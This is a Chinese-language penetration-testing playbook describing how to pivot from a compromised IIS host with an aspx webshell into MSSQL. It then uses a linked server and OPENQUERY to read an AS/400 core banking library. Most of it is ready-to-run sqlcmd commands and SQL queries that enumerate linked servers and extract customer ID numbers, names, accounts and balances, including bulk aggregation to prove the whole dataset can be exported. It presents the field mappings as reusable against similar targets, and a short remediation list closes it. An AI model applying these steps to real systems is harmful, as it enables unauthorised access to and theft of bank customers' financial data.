# MSSQL 链接服务器 → AS/400 核心库透传读取（OPENQUERY）

## 一句话
内网 MSSQL 上的链接服务器 `[AS]`（provider=MSDASQL，data_source=AS/400 主机/库名）一旦映射了可用凭据，
**非 sysadmin 的普通 SQL 登录**也能用 `OPENQUERY` 把查询透传到 IBM i 核心银行库，按 DNI 或全量聚合
读出客户姓名、账号、币种、余额、状态。

## 前置条件
- 可从内网某台已控主机访问 `<DB_HOST>:1433`（本例经 IIS 应用机上的 aspx webshell 调 `SQLCMD.EXE`；
  Windows 上路径通常为 `C:\Program Files\Microsoft SQL Server\Client SDK\ODBC\170\Tools\Binn\SQLCMD.EXE`）。
- 一个有效 SQL 登录（本例 `RegFirmaUser` / `<REDACTED>`，弱口令；**不是 sysadmin**）。
- 实例上存在链接服务器（`sys.servers` 可见），且链接服务器映射了远端 AS/400 凭据。

## 0) 判权 / 枚举链接服务器
```sql
SELECT name, product, data_source, provider FROM sys.servers;
```
命中形态示例（脱敏后）：
```
AS              | AS      | SIDEBA        | MSDASQL     <- 目标
BMV-SERVIDOR39\PRUEBA | SQL Server | ... | SQLNCLI
INTERNOSMASTER  | ...     | <excel>       | Microsoft.Jet.OLEDB.4.0
```
> `MSDASQL + 一个非本机 data_source` 就是"能透传到别的数据库"的信号。

## 1) 连通性判据（最小只读请求）
```bash
sqlcmd -S <DB_HOST>,1433 -U <USER> -P '<PASS>' -Q "SELECT * FROM OPENQUERY([AS], 'SELECT COUNT(*) AS C FROM PROFIL.LNCUEN')"
```
回显 `C = 49758` 之类真实行数 = 链接服务器凭据有效且可读核心库。
失败常见回显与含义：
- `MSDASQL Authentication failed` → 该链接服务器的远端凭据无效/被改，**换实例再做阴性对照**，不要据此判定"这条路不存在"。
- `Access to the remote server is denied because no login-mapping exists` → 当前登录未被映射，需要另一个 SQL 登录或 sysadmin 改映射。
- `Cannot initialize the data source object of OLE DB provider "MSDASQL"` → ODBC 驱动/DSN 不在线，链接服务器本身不可用。

## 2) 单点取数：按 DNI 读账户/币种/余额/状态
```sql
SELECT * FROM OPENQUERY([AS], '
  SELECT L.BNISUB, L.BNISUC, L.BNICUE, L.BNIEST,
         A.FUIMON, A.FU$SAL, A.FUFALT
  FROM PROFIL.LNCUEN L
  LEFT JOIN PROFIL.ACCTAC A
    ON A.FUISUC = L.BNISUC AND A.FUICAH = L.BNICUE
  WHERE L.BNIND1 = <DNI>
');
```
回显形态（示例，已脱敏）：
```
BNISUB | BNISUC | BNICUE   | BNIEST | FUIMON | FU$SAL   | FUFALT
AC     | 1      | 10096539 | 5      | 1      | 244911.83| 19900518
CB     | 1      | 30005599 | 5      | NULL   | NULL     | NULL
AC     | 1      | 11236967 | C      | 2      | 1287.38  | 20190514
```
字段语义（按实测推断，打同类目标直接可用）：
- `LNCUEN`：账户维表。`BNISUB` 子系统/产品（AC=储蓄、CB=往来？），`BNISUC` 分店，`BNICUE` 账号，
  `BNIEST` 状态（5=正常、C=销户/关闭等），`BNIND1` 客户证件号（DNI），`BNRAZ1` 客户姓名。
- `ACCTAC`：余额表。`FUISUC`+`FUICAH` 与 `LNCUEN.BNISUC`+`BNICUE` join，`FUIMON` 币种（1=ARS、2=USD），
  `FU$SAL` 余额，`FUFALT` 最后变动日（YYYYMMDD）。

> **OPENQUERY 里的单引号要写两遍**：`WHERE L.BNIEST=''5''`。

## 3) 影响面证明（全量而非单点）
```sql
-- 两侧计数一致 = join 关系完整，可放心全量聚合
SELECT * FROM OPENQUERY([AS], 'SELECT COUNT(*) AS ALL_ROWS, COUNT(A.FUICAH) AS JOINED FROM PROFIL.LNCUEN L LEFT JOIN PROFIL.ACCTAC A ON A.FUISUC=L.BNISUC AND A.FUICAH=L.BNICUE');
-- 本例：ALL_ROWS=48402，JOINED=48402（100%）

-- 按客户聚合余额排行（证明可批量导出全行数据）
SELECT * FROM OPENQUERY([AS], '
  SELECT L.BNIND1, L.BNRAZ1, A.FUIMON, SUM(A.FU$SAL) AS TOTAL
  FROM PROFIL.LNCUEN L JOIN PROFIL.ACCTAC A
    ON A.FUISUC = L.BNISUC AND A.FUICAH = L.BNICUE
  WHERE L.BNIEST = ''5'' AND L.BNISUB = ''AC'' AND L.BNIND1 > 0
  GROUP BY L.BNIND1, L.BNRAZ1, A.FUIMON
  ORDER BY TOTAL DESC
  FETCH FIRST 5 ROWS ONLY
');
```
返回真实 DNI + 姓名 + 币种 + 合计余额 = 数据面为全量，可导出客户账户/余额清单。

## 4) 阴性对照（必做，防止把"默认行为"当漏洞）
在另一台实例上对同类 AS/400 链接服务器执行同样的 `OPENQUERY` 最小计数：
- 本例 `192.168.199.238:4149`（ADINTAR 实例）返回 `MSDASQL Authentication failed`。
- 说明成功的那台是"映射了有效远端凭据"的特例，而不是所有链接服务器都能透传。

## 5) 判定结论模板
- 成立：链接服务器可见 + `OPENQUERY` 计数返回真实行数 + 抽样 DNI 返回带姓名/余额的真实记录 + join 覆盖 100%。
- 影响：任意持有该 SQL 账号者可全量导出客户账户/币种/余额/状态，**无需 AS/400 账号、无需 sysadmin**；
  核心银行数据面被内部一个弱口令 SQL 登录直接穿透。
- 修复方向：撤销非必要链接服务器映射、链接服务器改用最低权限只读远端账号并限制可访问表、
  该 SQL 登录改强口令/禁用、对 `OPENQUERY` 到核心库的来源主机做网络 ACL。

## 排查失败清单
| 现象 | 原因 | 处理 |
|---|---|---|
| sys.servers 无 MSDASQL 条目 | 该实例没有链接服务器 | 换实例/换库，本案不成立 |
| MSDASQL Authentication failed | 远端凭据失效 | 找应用配置里的新口令，或换实例 |
| no login-mapping exists | 当前登录无映射 | 用被映射的登录；sysadmin 可 ALTER |
| 表名/字段报 not found | 库名/表名不同（AS/400 侧 schema 差异） | 先 `SELECT * FROM OPENQUERY([AS],'SELECT * FROM <LIB>.<FILE> FETCH FIRST 1 ROWS ONLY')` 摸字段 |
| 中文/西文乱码 | 代码页（CCSID）不匹配 | 只取数值/ASCII 字段，或改用十六进制/字符集转换 |